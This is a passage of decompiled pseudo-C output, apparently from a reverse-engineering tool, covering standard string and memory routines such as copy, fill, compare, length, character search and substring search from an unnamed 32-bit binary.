        uVar8 = uVar5 & 0xfffffffc;
        param_1 = (undefined8 *)((int)puVar3 + uVar8 * 4);
        puVar6 = puVar2;
        uVar9 = uVar8;
        do {
          uVar12 = *puVar6;
          uVar13 = puVar6[1];
          puVar6 = puVar6 + 2;
          uVar9 = uVar9 - 4;
          *puVar3 = uVar12;
          puVar3[1] = uVar13;
          puVar3 = puVar3 + 2;
        } while (uVar9 != 0);
        puVar10 = (undefined8 *)((int)puVar10 + uVar8 * -4);
        puVar2 = (undefined8 *)((int)puVar2 + uVar8 * 4);
        param_2 = puVar2;
        puVar3 = param_1;
        param_3 = puVar10;
        if (uVar5 == uVar8) goto LAB_00061804;
      }
      do {
        param_2 = (undefined8 *)((int)puVar2 + 4);
        param_3 = (undefined8 *)((int)puVar10 + -4);
        param_1 = (undefined8 *)((int)puVar3 + 4);
        *(undefined4 *)puVar3 = *(undefined4 *)puVar2;
        puVar2 = param_2;
        puVar3 = param_1;
        puVar10 = param_3;
      } while ((undefined8 *)0x3 < param_3);
    }
  }
LAB_00061804:
  if (param_3 != (undefined8 *)0x0) {
    if (((undefined8 *)0xf < param_3) && (0xf < (uint)((int)param_1 - (int)param_2))) {
      puVar10 = (undefined8 *)((uint)param_3 & 0xfffffff0);
      puVar3 = (undefined8 *)((int)param_1 + (int)puVar10);
      puVar6 = puVar10;
      puVar2 = param_2;
      do {
        uVar12 = *puVar2;
        uVar13 = puVar2[1];
        puVar2 = puVar2 + 2;
        puVar6 = puVar6 + -2;
        *param_1 = uVar12;
        param_1[1] = uVar13;
        param_1 = param_1 + 2;
      } while (puVar6 != (undefined8 *)0x0);
      if (param_3 == puVar10) {
        return;
      }
      param_3 = (undefined8 *)((uint)param_3 & 0xf);
      param_2 = (undefined8 *)((int)param_2 + (int)puVar10);
      param_1 = puVar3;
    }
    do {
      param_3 = (undefined8 *)((int)param_3 + -1);
      *(undefined1 *)param_1 = *(undefined1 *)param_2;
      param_2 = (undefined8 *)((int)param_2 + 1);
      param_1 = (undefined8 *)((int)param_1 + 1);
    } while (param_3 != (undefined8 *)0x0);
  }
  return;
}


// ---------------------------------------------------------
// Function: FUN_00061b28 @ 00061b28
// ---------------------------------------------------------

void FUN_00061b28(byte *param_1,byte param_2,uint param_3)

{
  int iVar1;
  byte *pbVar2;
  uint uVar3;
  uint uVar4;
  
  if (param_3 != 0) {
    *param_1 = param_2;
    param_1[param_3 - 1] = param_2;
    if (2 < param_3) {
      param_1[2] = param_2;
      param_1[1] = param_2;
      param_1[param_3 - 3] = param_2;
      param_1[param_3 - 2] = param_2;
      if (6 < param_3) {
        param_1[3] = param_2;
        param_1[param_3 - 4] = param_2;
        if (param_3 < 9) {
          return;
        }
        iVar1 = (uint)param_2 * 0x1010101;
        pbVar2 = param_1 + (-(int)param_1 & 3U);
        *(int *)pbVar2 = iVar1;
        uVar3 = param_3 - (-(int)param_1 & 3U) & 0xfffffffc;
        *(int *)(pbVar2 + (uVar3 - 4)) = iVar1;
        if (8 < uVar3) {
          *(int *)(pbVar2 + 4) = iVar1;
          *(int *)(pbVar2 + 8) = iVar1;
          *(int *)(pbVar2 + (uVar3 - 0xc)) = iVar1;
          *(int *)(pbVar2 + (uVar3 - 8)) = iVar1;
          if (0x18 < uVar3) {
            *(int *)(pbVar2 + 0xc) = iVar1;
            *(int *)(pbVar2 + 0x10) = iVar1;
            *(int *)(pbVar2 + 0x14) = iVar1;
            *(int *)(pbVar2 + 0x18) = iVar1;
            *(int *)(pbVar2 + (uVar3 - 0x1c)) = iVar1;
            *(int *)(pbVar2 + (uVar3 - 0x18)) = iVar1;
            *(int *)(pbVar2 + (uVar3 - 0x14)) = iVar1;
            *(int *)(pbVar2 + (uVar3 - 0x10)) = iVar1;
            uVar4 = (uint)pbVar2 & 4 | 0x18;
            uVar3 = uVar3 - uVar4;
            if (0x1f < uVar3) {
              pbVar2 = pbVar2 + uVar4;
              do {
                uVar3 = uVar3 - 0x20;
                *(int *)pbVar2 = iVar1;
                *(int *)(pbVar2 + 4) = iVar1;
                *(int *)(pbVar2 + 8) = iVar1;
                *(int *)(pbVar2 + 0xc) = iVar1;
                *(int *)(pbVar2 + 0x10) = iVar1;
                *(int *)(pbVar2 + 0x14) = iVar1;
                *(int *)(pbVar2 + 0x18) = iVar1;
                *(int *)(pbVar2 + 0x1c) = iVar1;
                pbVar2 = pbVar2 + 0x20;
              } while (0x1f < uVar3);
            }
          }
        }
      }
    }
  }
  return;
}


// ---------------------------------------------------------
// Function: FUN_00061c30 @ 00061c30
// ---------------------------------------------------------

void FUN_00061c30(uint *param_1,uint *param_2)

{
  byte bVar1;
  uint *puVar2;
  uint *puVar3;
  uint *puVar4;
  uint uVar5;
  uint uVar6;
  
  puVar2 = param_1;
  if (((uint)param_1 & 3) == 0) {
LAB_00061ca0:
    puVar2 = (uint *)((int)puVar2 + -5);
    do {
      puVar3 = (uint *)((int)puVar2 + 5);
      puVar2 = puVar2 + 1;
    } while ((~*puVar3 & 0x80808080 & *puVar3 + 0xfefefeff) == 0);
    do {
      puVar2 = (uint *)((int)puVar2 + 1);
    } while (*(byte *)puVar2 != 0);
  }
  else {
    if ((byte)*param_1 == 0) {
      uVar5 = (uint)param_2 ^ (uint)param_1;
      goto joined_r0x00061ce0;
    }
    puVar2 = (uint *)((int)param_1 + 1);
    if ((((uint)puVar2 & 3) == 0) ||
       ((*(byte *)puVar2 != 0 &&
        ((puVar2 = (uint *)((int)param_1 + 2), ((uint)puVar2 & 3) == 0 ||
         ((*(byte *)puVar2 != 0 &&
          ((puVar2 = (uint *)((int)param_1 + 3), ((uint)puVar2 & 3) == 0 ||
           ((*(byte *)puVar2 != 0 && (puVar2 = param_1 + 1, ((uint)puVar2 & 3) == 0))))))))))))
    goto LAB_00061ca0;
  }
  uVar5 = (uint)param_2 ^ (uint)puVar2;
  param_1 = puVar2;
joined_r0x00061ce0:
  puVar2 = param_2;
  puVar3 = param_1;
  if ((uVar5 & 3) == 0) {
    if (((uint)param_2 & 3) != 0) {
      uVar5 = *param_2;
      *(byte *)param_1 = (byte)uVar5;
      if ((byte)uVar5 == 0) {
        return;
      }
      puVar2 = (uint *)((int)param_2 + 1);
      puVar3 = (uint *)((int)param_1 + 1);
      if (((uint)puVar2 & 3) != 0) {
        bVar1 = *(byte *)puVar2;
        *(byte *)puVar3 = bVar1;
        if (bVar1 == 0) {
          return;
        }
        puVar2 = (uint *)((int)param_2 + 2);
        puVar3 = (uint *)((int)param_1 + 2);
        if (((uint)puVar2 & 3) != 0) {
          bVar1 = *(byte *)puVar2;
          *(byte *)puVar3 = bVar1;
          if (bVar1 == 0) {
            return;
          }
          puVar2 = (uint *)((int)param_2 + 3);
          puVar3 = (uint *)((int)param_1 + 3);
          if (((uint)puVar2 & 3) != 0) {
            bVar1 = *(byte *)puVar2;
            *(byte *)puVar3 = bVar1;
            if (bVar1 == 0) {
              return;
            }
            puVar3 = param_1 + 1;
            puVar2 = param_2 + 1;
          }
        }
      }
    }
    uVar5 = *puVar2;
    puVar4 = puVar3;
    if ((uVar5 + 0xfefefeff & ~uVar5 & 0x80808080) == 0) {
      do {
        puVar2 = puVar2 + 1;
        uVar6 = *puVar2;
        puVar3 = puVar4 + 1;
        *puVar4 = uVar5;
        puVar4 = puVar3;
        uVar5 = uVar6;
      } while ((~uVar6 & 0x80808080 & uVar6 + 0xfefefeff) == 0);
      uVar5 = uVar6 & 0xff;
    }
    else {
      uVar5 = uVar5 & 0xff;
    }
  }
  else {
    uVar5 = (uint)(byte)*param_2;
  }
  *(byte *)puVar3 = (byte)uVar5;
  if (uVar5 == 0) {
    return;
  }
  do {
    puVar3 = (uint *)((int)puVar3 + 1);
    puVar2 = (uint *)((int)puVar2 + 1);
    bVar1 = *(byte *)puVar2;
    *(byte *)puVar3 = bVar1;
  } while (bVar1 != 0);
  return;
}


// ---------------------------------------------------------
// Function: FUN_00061dfc @ 00061dfc
// ---------------------------------------------------------

uint * FUN_00061dfc(uint *param_1,uint param_2)

{
  uint *puVar1;
  uint *puVar2;
  uint uVar3;
  uint uVar4;
  uint unaff_r5;
  bool bVar5;
  
  param_2 = param_2 & 0xff;
  if (param_2 == 0) {
    puVar2 = param_1;
    if (((uint)param_1 & 3) != 0) {
      if ((byte)*param_1 == 0) {
        return param_1;
      }
      puVar2 = (uint *)((int)param_1 + 1);
      if (((uint)puVar2 & 3) != 0) {
        if (*(byte *)puVar2 == 0) {
          return puVar2;
        }
        puVar2 = (uint *)((int)param_1 + 2);
        if (((uint)puVar2 & 3) != 0) {
          if (*(byte *)puVar2 == 0) {
            return puVar2;
          }
          puVar2 = (uint *)((int)param_1 + 3);
          if (((uint)puVar2 & 3) != 0) {
            if (*(byte *)puVar2 == 0) {
              return puVar2;
            }
            puVar2 = param_1 + 1;
            if (((uint)puVar2 & 3) != 0) {
              return puVar2;
            }
          }
        }
      }
    }
    puVar2 = (uint *)((int)puVar2 + -5);
    do {
      puVar1 = (uint *)((int)puVar2 + 5);
      puVar2 = puVar2 + 1;
    } while ((~*puVar1 & 0x80808080 & *puVar1 + 0xfefefeff) == 0);
    do {
      puVar2 = (uint *)((int)puVar2 + 1);
    } while (*(byte *)puVar2 != 0);
    return puVar2;
  }
  puVar2 = param_1;
  if (((uint)param_1 & 3) != 0) {
    if ((byte)*param_1 == 0) {
      return param_1;
    }
    if ((byte)*param_1 == param_2) {
      return param_1;
    }
    puVar2 = (uint *)((int)param_1 + 1);
    if (((uint)puVar2 & 3) != 0) {
      if (*(byte *)puVar2 == 0 || *(byte *)puVar2 == param_2) {
        return puVar2;
      }
      puVar2 = (uint *)((int)param_1 + 2);
      if (((uint)puVar2 & 3) != 0) {
        if (*(byte *)puVar2 == 0 || *(byte *)puVar2 == param_2) {
          return puVar2;
        }
        puVar2 = (uint *)((int)param_1 + 3);
        if (((uint)puVar2 & 3) != 0) {
          if (*(byte *)puVar2 == 0 || *(byte *)puVar2 == param_2) {
            return puVar2;
          }
          puVar2 = param_1 + 1;
        }
      }
    }
  }
  uVar3 = *puVar2;
  if ((uVar3 + 0xfefefeff & ~uVar3 & 0x80808080) == 0) {
    do {
      uVar3 = uVar3 ^ param_2 * 0x1010101;
      uVar4 = uVar3 + 0xfefefeff;
      uVar3 = ~uVar3 & 0x80808080;
      bVar5 = (uVar3 & uVar4) == 0;
      if (bVar5) {
        puVar2 = puVar2 + 1;
        uVar3 = *puVar2;
        uVar4 = uVar3 + 0xfefefeff;
        unaff_r5 = ~uVar3 & 0x80808080;
      }
    } while (bVar5 && (unaff_r5 & uVar4) == 0);
  }
  puVar2 = (uint *)((int)puVar2 + -1);
  do {
    puVar2 = (uint *)((int)puVar2 + 1);
  } while (*(byte *)puVar2 != 0 && *(byte *)puVar2 != param_2);
  return puVar2;
}


// ---------------------------------------------------------
// Function: FUN_00061fa4 @ 00061fa4
// ---------------------------------------------------------

int FUN_00061fa4(byte *param_1,byte *param_2)

{
  byte *pbVar1;
  byte *pbVar2;
  uint uVar3;
  uint uVar4;
  
  uVar3 = (uint)*param_1;
  uVar4 = (uint)*param_2;
  if ((uVar3 != 0) && (uVar3 == uVar4)) {
    pbVar1 = param_1 + 1;
    pbVar2 = param_2 + 1;
    do {
      uVar3 = (uint)*pbVar1;
      uVar4 = (uint)*pbVar2;
      if (uVar3 == 0) break;
      pbVar1 = pbVar1 + 1;
      pbVar2 = pbVar2 + 1;
    } while (uVar3 == uVar4);
  }
  return uVar3 - uVar4;
}


// ---------------------------------------------------------
// Function: FUN_00061fe4 @ 00061fe4
// ---------------------------------------------------------

void FUN_00061fe4(uint *param_1,uint *param_2)

{
  byte bVar1;
  uint *puVar2;
  uint *puVar3;
  uint *puVar4;
  uint uVar5;
  uint uVar6;
  
  puVar2 = param_2;
  puVar3 = param_1;
  if ((((uint)param_2 ^ (uint)param_1) & 3) == 0) {
    if (((uint)param_2 & 3) != 0) {
      uVar5 = *param_2;
      *(byte *)param_1 = (byte)uVar5;
      if ((byte)uVar5 == 0) {
        return;
      }
      puVar2 = (uint *)((int)param_2 + 1);
      puVar3 = (uint *)((int)param_1 + 1);
      if (((uint)puVar2 & 3) != 0) {
        bVar1 = *(byte *)puVar2;
        *(byte *)puVar3 = bVar1;
        if (bVar1 == 0) {
          return;
        }
        puVar2 = (uint *)((int)param_2 + 2);
        puVar3 = (uint *)((int)param_1 + 2);
        if (((uint)puVar2 & 3) != 0) {
          bVar1 = *(byte *)puVar2;
          *(byte *)puVar3 = bVar1;
          if (bVar1 == 0) {
            return;
          }
          puVar2 = (uint *)((int)param_2 + 3);
          puVar3 = (uint *)((int)param_1 + 3);
          if (((uint)puVar2 & 3) != 0) {
            bVar1 = *(byte *)puVar2;
            *(byte *)puVar3 = bVar1;
            if (bVar1 == 0) {
              return;
            }
            puVar2 = param_2 + 1;
            puVar3 = param_1 + 1;
          }
        }
      }
    }
    uVar5 = *puVar2;
    puVar4 = puVar3;
    if ((uVar5 + 0xfefefeff & ~uVar5 & 0x80808080) == 0) {
      do {
        puVar2 = puVar2 + 1;
        uVar6 = *puVar2;
        puVar3 = puVar4 + 1;
        *puVar4 = uVar5;
        puVar4 = puVar3;
        uVar5 = uVar6;
      } while ((~uVar6 & 0x80808080 & uVar6 + 0xfefefeff) == 0);
      uVar5 = uVar6 & 0xff;
    }
    else {
      uVar5 = uVar5 & 0xff;
    }
  }
  else {
    uVar5 = (uint)(byte)*param_2;
  }
  *(byte *)puVar3 = (byte)uVar5;
  if (uVar5 != 0) {
    do {
      puVar3 = (uint *)((int)puVar3 + 1);
      puVar2 = (uint *)((int)puVar2 + 1);
      bVar1 = *(byte *)puVar2;
      *(byte *)puVar3 = bVar1;
    } while (bVar1 != 0);
    return;
  }
  return;
}


// ---------------------------------------------------------
// Function: FUN_00062104 @ 00062104
// ---------------------------------------------------------

undefined4 FUN_00062104(char *param_1)

{
  uint *puVar1;
  char *pcVar2;
  int iVar3;
  undefined4 uVar4;
  
  pcVar2 = param_1;
  if ((((uint)param_1 & 3) == 0) ||
     ((*param_1 != '\0' &&
      ((pcVar2 = param_1 + 1, ((uint)pcVar2 & 3) == 0 ||
       ((*pcVar2 != '\0' &&
        ((pcVar2 = param_1 + 2, ((uint)pcVar2 & 3) == 0 ||
         ((*pcVar2 != '\0' &&
          ((pcVar2 = param_1 + 3, ((uint)pcVar2 & 3) == 0 ||
           ((*pcVar2 != '\0' && (pcVar2 = param_1 + 4, ((uint)pcVar2 & 3) == 0)))))))))))))))) {
    pcVar2 = pcVar2 + -5;
    do {
      puVar1 = (uint *)(pcVar2 + 5);
      pcVar2 = pcVar2 + 4;
    } while ((~*puVar1 & 0x80808080 & *puVar1 + 0xfefefeff) == 0);
    do {
      pcVar2 = pcVar2 + 1;
    } while (*pcVar2 != '\0');
  }
  iVar3 = FUN_0005c234(pcVar2 + (1 - (int)param_1));
  if (iVar3 == 0) {
    return 0;
  }
  uVar4 = FUN_00036ff0(iVar3,param_1,pcVar2 + (1 - (int)param_1));
  return uVar4;
}


// ---------------------------------------------------------
// Function: FUN_000621e4 @ 000621e4
// ---------------------------------------------------------

int FUN_000621e4(char *param_1)

{
  uint *puVar1;
  char *pcVar2;
  
  pcVar2 = param_1;
  if (((uint)param_1 & 3) != 0) {
    if (*param_1 == '\0') {
      return 0;
    }
    pcVar2 = param_1 + 1;
    if ((((uint)pcVar2 & 3) != 0) &&
       ((*pcVar2 == '\0' ||
        ((pcVar2 = param_1 + 2, ((uint)pcVar2 & 3) != 0 &&
         ((*pcVar2 == '\0' ||
          ((pcVar2 = param_1 + 3, ((uint)pcVar2 & 3) != 0 &&
           ((*pcVar2 == '\0' || (pcVar2 = param_1 + 4, ((uint)pcVar2 & 3) != 0))))))))))))
    goto LAB_00062294;
  }
  pcVar2 = pcVar2 + -5;
  do {
    puVar1 = (uint *)(pcVar2 + 5);
    pcVar2 = pcVar2 + 4;
  } while ((~*puVar1 & 0x80808080 & *puVar1 + 0xfefefeff) == 0);
  do {
    pcVar2 = pcVar2 + 1;
  } while (*pcVar2 != '\0');
LAB_00062294:
  return (int)pcVar2 - (int)param_1;
}


// ---------------------------------------------------------
// Function: FUN_0006229c @ 0006229c
// ---------------------------------------------------------

int FUN_0006229c(byte *param_1,byte *param_2,int param_3)

{
  uint uVar1;
  bool bVar2;
  
  if (param_3 == 0) {
    return 0;
  }
  uVar1 = (uint)*param_1;
  if (uVar1 != 0) {
    param_3 = param_3 + -1;
    do {
      param_1 = param_1 + 1;
      bVar2 = param_3 == 0;
      param_3 = param_3 + -1;
      if ((uVar1 != *param_2) || (*param_2 == 0 || bVar2)) goto LAB_000622f8;
      uVar1 = (uint)*param_1;
      param_2 = param_2 + 1;
    } while (uVar1 != 0);
  }
  uVar1 = 0;
LAB_000622f8:
  return uVar1 - *param_2;
}


// ---------------------------------------------------------
// Function: FUN_00062304 @ 00062304
// ---------------------------------------------------------

void FUN_00062304(uint *param_1,uint *param_2,uint param_3)

{
  char cVar1;
  uint uVar2;
  char *pcVar3;
  uint uVar4;
  uint *puVar5;
  uint *puVar6;
  char *pcVar7;
  
  if ((((uint)param_2 ^ (uint)param_1) & 3) == 0) {
    uVar2 = param_3;
    if (param_3 != 0) {
      uVar2 = 1;
    }
    puVar5 = param_2;
    puVar6 = param_1;
    uVar4 = param_3;
    if (((uint)param_2 & 3) == 0 || param_3 == 0) {
LAB_000623a4:
      if (uVar2 == 0) {
        return;
      }
      cVar1 = (char)*puVar5;
      param_3 = uVar4;
      param_1 = puVar6;
      param_2 = puVar5;
    }
    else {
      uVar2 = *param_2;
      *(char *)param_1 = (char)uVar2;
      if ((char)uVar2 == '\0') goto LAB_0006249c;
      uVar4 = param_3 - 1;
      puVar5 = (uint *)((int)param_2 + 1);
      puVar6 = (uint *)((int)param_1 + 1);
      uVar2 = uVar4;
      if (uVar4 != 0) {
        uVar2 = 1;
      }
      if (((uint)puVar5 & 3) == 0 || uVar4 == 0) goto LAB_000623a4;
      cVar1 = *(char *)puVar5;
      *(char *)puVar6 = cVar1;
      if (cVar1 == '\0') goto LAB_0006249c;
      uVar4 = param_3 - 2;
      puVar5 = (uint *)((int)param_2 + 2);
      puVar6 = (uint *)((int)param_1 + 2);
      uVar2 = uVar4;
      if (uVar4 != 0) {
        uVar2 = 1;
      }
      if (((uint)puVar5 & 3) == 0 || uVar4 == 0) goto LAB_000623a4;
      cVar1 = *(char *)puVar5;
      *(char *)puVar6 = cVar1;
      if (cVar1 == '\0') goto LAB_0006249c;
      uVar4 = param_3 - 3;
      puVar5 = (uint *)((int)param_2 + 3);
      puVar6 = (uint *)((int)param_1 + 3);
      uVar2 = uVar4;
      if (uVar4 != 0) {
        uVar2 = 1;
      }
      if (((uint)puVar5 & 3) == 0 || uVar4 == 0) goto LAB_000623a4;
      cVar1 = *(char *)puVar5;
      *(char *)puVar6 = cVar1;
      if (cVar1 == '\0') goto LAB_0006249c;
      if (param_3 - 4 == 0) {
        return;
      }
      cVar1 = (char)param_2[1];
      param_3 = param_3 - 4;
      param_1 = param_1 + 1;
      param_2 = param_2 + 1;
    }
    if (cVar1 == '\0') {
      puVar6 = param_1;
      uVar4 = param_3;
      if (param_3 == 0) {
        return;
      }
      goto LAB_0006249c;
    }
    for (; 3 < param_3; param_3 = param_3 - 4) {
      uVar2 = *param_2;
      if ((~uVar2 & 0x80808080 & uVar2 + 0xfefefeff) != 0) goto LAB_00062328;
      *param_1 = uVar2;
      param_2 = param_2 + 1;
      param_1 = param_1 + 1;
    }
  }
  while( true ) {
    if (param_3 == 0) {
      return;
    }
LAB_00062328:
    uVar2 = *param_2;
    *(char *)param_1 = (char)uVar2;
    puVar6 = param_1;
    uVar4 = param_3;
    if ((char)uVar2 == '\0') break;
    param_1 = (uint *)((int)param_1 + 1);
    param_2 = (uint *)((int)param_2 + 1);
    param_3 = param_3 - 1;
  }
LAB_0006249c:
  *(char *)puVar6 = '\0';
  *(char *)((int)puVar6 + (uVar4 - 1)) = '\0';
  if (uVar4 < 3) {
    return;
  }
  ((char *)((int)puVar6 + 1))[0] = '\0';
  ((char *)((int)puVar6 + 1))[1] = '\0';
  pcVar3 = (char *)((int)puVar6 + (uVar4 - 3));
  pcVar3[0] = '\0';
  pcVar3[1] = '\0';
  if (uVar4 < 7) {
    return;
  }
  *(char *)((int)puVar6 + 3) = '\0';
  *(char *)((int)puVar6 + (uVar4 - 4)) = '\0';
  if (uVar4 < 9) {
    return;
  }
  pcVar7 = (char *)((int)puVar6 + (-(int)puVar6 & 3U));
  pcVar7[0] = '\0';
  pcVar7[1] = '\0';
  pcVar7[2] = '\0';
  pcVar7[3] = '\0';
  uVar2 = uVar4 - (-(int)puVar6 & 3U) & 0xfffffffc;
  pcVar3 = pcVar7 + (uVar2 - 4);
  pcVar3[0] = '\0';
  pcVar3[1] = '\0';
  pcVar3[2] = '\0';
  pcVar3[3] = '\0';
  if (8 < uVar2) {
    pcVar7[4] = '\0';
    pcVar7[5] = '\0';
    pcVar7[6] = '\0';
    pcVar7[7] = '\0';
    pcVar7[8] = '\0';
    pcVar7[9] = '\0';
    pcVar7[10] = '\0';
    pcVar7[0xb] = '\0';
    pcVar3 = pcVar7 + (uVar2 - 0xc);
    pcVar3[0] = '\0';
    pcVar3[1] = '\0';
    pcVar3[2] = '\0';
    pcVar3[3] = '\0';
    pcVar3 = pcVar7 + (uVar2 - 8);
    pcVar3[0] = '\0';
    pcVar3[1] = '\0';
    pcVar3[2] = '\0';
    pcVar3[3] = '\0';
    if (uVar2 < 0x19) {
      return;
    }
    pcVar3 = pcVar7 + (uVar2 - 0x1c);
    pcVar7[0xc] = '\0';
    pcVar7[0xd] = '\0';
    pcVar7[0xe] = '\0';
    pcVar7[0xf] = '\0';
    pcVar7[0x10] = '\0';
    pcVar7[0x11] = '\0';
    pcVar7[0x12] = '\0';
    pcVar7[0x13] = '\0';
    pcVar7[0x14] = '\0';
    pcVar7[0x15] = '\0';
    pcVar7[0x16] = '\0';
    pcVar7[0x17] = '\0';
    pcVar7[0x18] = '\0';
    pcVar7[0x19] = '\0';
    pcVar7[0x1a] = '\0';
    pcVar7[0x1b] = '\0';
    pcVar3[0] = '\0';
    pcVar3[1] = '\0';
    pcVar3[2] = '\0';
    pcVar3[3] = '\0';
    pcVar3[4] = '\0';
    pcVar3[5] = '\0';
    pcVar3[6] = '\0';
    pcVar3[7] = '\0';
    pcVar3 = pcVar7 + (uVar2 - 0x14);
    pcVar3[0] = '\0';
    pcVar3[1] = '\0';
    pcVar3[2] = '\0';
    pcVar3[3] = '\0';
    pcVar3[4] = '\0';
    pcVar3[5] = '\0';
    pcVar3[6] = '\0';
    pcVar3[7] = '\0';
    uVar4 = (uint)pcVar7 & 4 | 0x18;
    uVar2 = uVar2 - uVar4;
    if (uVar2 < 0x20) {
      return;
    }
    pcVar7 = pcVar7 + uVar4;
    do {
      pcVar7[0] = '\0';
      pcVar7[1] = '\0';
      pcVar7[2] = '\0';
      pcVar7[3] = '\0';
      pcVar7[4] = '\0';
      pcVar7[5] = '\0';
      pcVar7[6] = '\0';
      pcVar7[7] = '\0';
      pcVar7[8] = '\0';
      pcVar7[9] = '\0';
      pcVar7[10] = '\0';
      pcVar7[0xb] = '\0';
      pcVar7[0xc] = '\0';
      pcVar7[0xd] = '\0';
      pcVar7[0xe] = '\0';
      pcVar7[0xf] = '\0';
      uVar2 = uVar2 - 0x20;
      pcVar7[0x10] = '\0';
      pcVar7[0x11] = '\0';
      pcVar7[0x12] = '\0';
      pcVar7[0x13] = '\0';
      pcVar7[0x14] = '\0';
      pcVar7[0x15] = '\0';
      pcVar7[0x16] = '\0';
      pcVar7[0x17] = '\0';
      pcVar7[0x18] = '\0';
      pcVar7[0x19] = '\0';
      pcVar7[0x1a] = '\0';
      pcVar7[0x1b] = '\0';
      pcVar7[0x1c] = '\0';
      pcVar7[0x1d] = '\0';
      pcVar7[0x1e] = '\0';
      pcVar7[0x1f] = '\0';
      pcVar7 = pcVar7 + 0x20;
    } while (0x1f < uVar2);
    return;
  }
  return;
}


// ---------------------------------------------------------
// Function: FUN_00062558 @ 00062558
// ---------------------------------------------------------

void FUN_00062558(char *param_1)

{
  uint *puVar1;
  char *pcVar2;
  int iVar3;
  
  pcVar2 = param_1;
  if ((((uint)param_1 & 3) == 0) ||
     ((*param_1 != '\0' &&
      ((pcVar2 = param_1 + 1, ((uint)pcVar2 & 3) == 0 ||
       ((*pcVar2 != '\0' &&
        ((pcVar2 = param_1 + 2, ((uint)pcVar2 & 3) == 0 ||
         ((*pcVar2 != '\0' &&
          ((pcVar2 = param_1 + 3, ((uint)pcVar2 & 3) == 0 ||
           ((*pcVar2 != '\0' && (pcVar2 = param_1 + 4, ((uint)pcVar2 & 3) == 0)))))))))))))))) {
    pcVar2 = pcVar2 + -5;
    do {
      puVar1 = (uint *)(pcVar2 + 5);
      pcVar2 = pcVar2 + 4;
    } while ((~*puVar1 & 0x80808080 & *puVar1 + 0xfefefeff) == 0);
    do {
      pcVar2 = pcVar2 + 1;
    } while (*pcVar2 != '\0');
  }
  iVar3 = (int)pcVar2 - (int)param_1;
  do {
    if (iVar3 == -1) {
      return;
    }
    pcVar2 = param_1 + iVar3;
    iVar3 = iVar3 + -1;
  } while (*pcVar2 != '/');
  return;
}


// ---------------------------------------------------------
// Function: FUN_00062638 @ 00062638
// ---------------------------------------------------------

int FUN_00062638(byte *param_1,byte *param_2)

{
  byte bVar1;
  byte *pbVar2;
  uint uVar3;
  uint local_30 [8];
  
  uVar3 = (uint)*param_2;
  local_30[0] = 0;
  local_30[1] = 0;
  local_30[2] = 0;
  local_30[3] = 0;
  local_30[4] = 0;
  local_30[5] = 0;
  local_30[6] = 0;
  local_30[7] = 0;
  if (uVar3 != 0) {
    if (param_2[1] == 0) {
      pbVar2 = param_1 + -1;
      do {
        pbVar2 = pbVar2 + 1;
      } while (*pbVar2 == uVar3);
    }
    else {
      pbVar2 = param_2 + 1;
      do {
        bVar1 = *pbVar2;
        local_30[uVar3 >> 5] = local_30[uVar3 >> 5] | 1 << (uVar3 & 0x1f);
        pbVar2 = pbVar2 + 1;
        uVar3 = (uint)bVar1;
      } while (bVar1 != 0);
      bVar1 = *param_1;
      pbVar2 = param_1;
      while ((bVar1 != 0 && ((local_30[bVar1 >> 5] >> (bVar1 & 0x1f) & 1) != 0))) {
        pbVar2 = pbVar2 + 1;
        bVar1 = *pbVar2;
      }
    }
    return (int)pbVar2 - (int)param_1;
  }
  return 0;
}


// ---------------------------------------------------------
// Function: FUN_000626fc @ 000626fc
// ---------------------------------------------------------

byte * FUN_000626fc(byte *param_1,uint *param_2)

{
  byte *pbVar1;
  byte bVar2;
  byte bVar3;
  byte bVar4;
  byte *pbVar5;
  uint *puVar6;
  byte *pbVar7;
  uint uVar8;
  ushort uVar9;
  ushort uVar10;
  int iVar11;
  uint uVar12;
  uint uVar13;
  byte *pbVar14;
  uint uVar15;
  uint uVar16;
  uint uVar17;
  uint uVar18;
  byte *pbVar19;
  int iVar20;
  bool bVar21;
  int iStack_45c;
  uint local_448 [256];
  uint auStack_48 [9];
  
  bVar4 = (byte)*param_2;
  if (bVar4 == 0) {
    return param_1;
  }
  pbVar5 = (byte *)FUN_00061dfc(param_1,bVar4);
  if (*pbVar5 != bVar4) {
    pbVar5 = (byte *)0x0;
  }
  if (pbVar5 == (byte *)0x0) {
    return (byte *)0x0;
  }
  bVar2 = *(byte *)((int)param_2 + 1);
  if (bVar2 == 0) {
    return pbVar5;
  }
  bVar3 = pbVar5[1];
  if (bVar3 == 0) {
    return (byte *)0x0;
  }
  if (*(byte *)((int)param_2 + 2) == 0) {
    uVar10 = CONCAT11(*pbVar5,bVar3);
    if (uVar10 == CONCAT11(bVar4,bVar2)) {
      return pbVar5;
    }
    do {
      uVar9 = (ushort)pbVar5[2];
      pbVar5 = pbVar5 + 1;
      if (uVar9 == 0) break;
      uVar10 = uVar9 | uVar10 << 8;
    } while (uVar10 != CONCAT11(bVar4,bVar2));
    if (uVar9 == 0) {
      pbVar5 = (byte *)0x0;
    }
    return pbVar5;
  }
  if (pbVar5[2] == 0) {
    return (byte *)0x0;
  }
  if (*(byte *)((int)param_2 + 3) == 0) {
    uVar17 = (uint)*(byte *)((int)param_2 + 2) << 8 | (uint)bVar2 << 0x10 | (uint)bVar4 << 0x18;
    uVar18 = (uint)pbVar5[2] << 8 | (uint)bVar3 << 0x10 | (uint)*pbVar5 << 0x18;
    if (uVar18 == uVar17) {
      return pbVar5;
    }
    pbVar5 = pbVar5 + 3;
    do {
      pbVar7 = pbVar5;
      uVar12 = (uint)*pbVar7;
      pbVar5 = pbVar7;
      if (uVar12 != 0) {
        pbVar5 = pbVar7 + 1;
        uVar18 = (uVar18 | uVar12) << 8;
      }
    } while (uVar12 != 0 && uVar18 != uVar17);
    if (uVar12 == 0) {
      return (byte *)0x0;
    }
    return pbVar7 + -2;
  }
  if (pbVar5[3] == 0) {
    return (byte *)0x0;
  }
  if ((byte)param_2[1] == 0) {
    pbVar19 = pbVar5 + 3;
    pbVar14 = (byte *)(uint)*pbVar19;
    pbVar7 = pbVar14;
    if (pbVar14 != (byte *)0x0) {
      pbVar7 = (byte *)0x1;
      uVar18 = *param_2;
      uVar17 = uVar18 << 0x18 | (uVar18 >> 8 & 0xff) << 0x10 | (uVar18 >> 0x10 & 0xff) << 8 |
               uVar18 >> 0x18;
      uVar18 = (uint)pbVar5[1] << 0x10 | (uint)*pbVar5 << 0x18 | (uint)pbVar5[2] << 8 |
               (uint)pbVar14;
      if (uVar18 != uVar17) {
        pbVar5 = pbVar5 + 4;
        do {
          pbVar19 = pbVar5;
          pbVar7 = (byte *)(uint)*pbVar19;
          bVar21 = pbVar7 != (byte *)0x0;
          if (bVar21) {
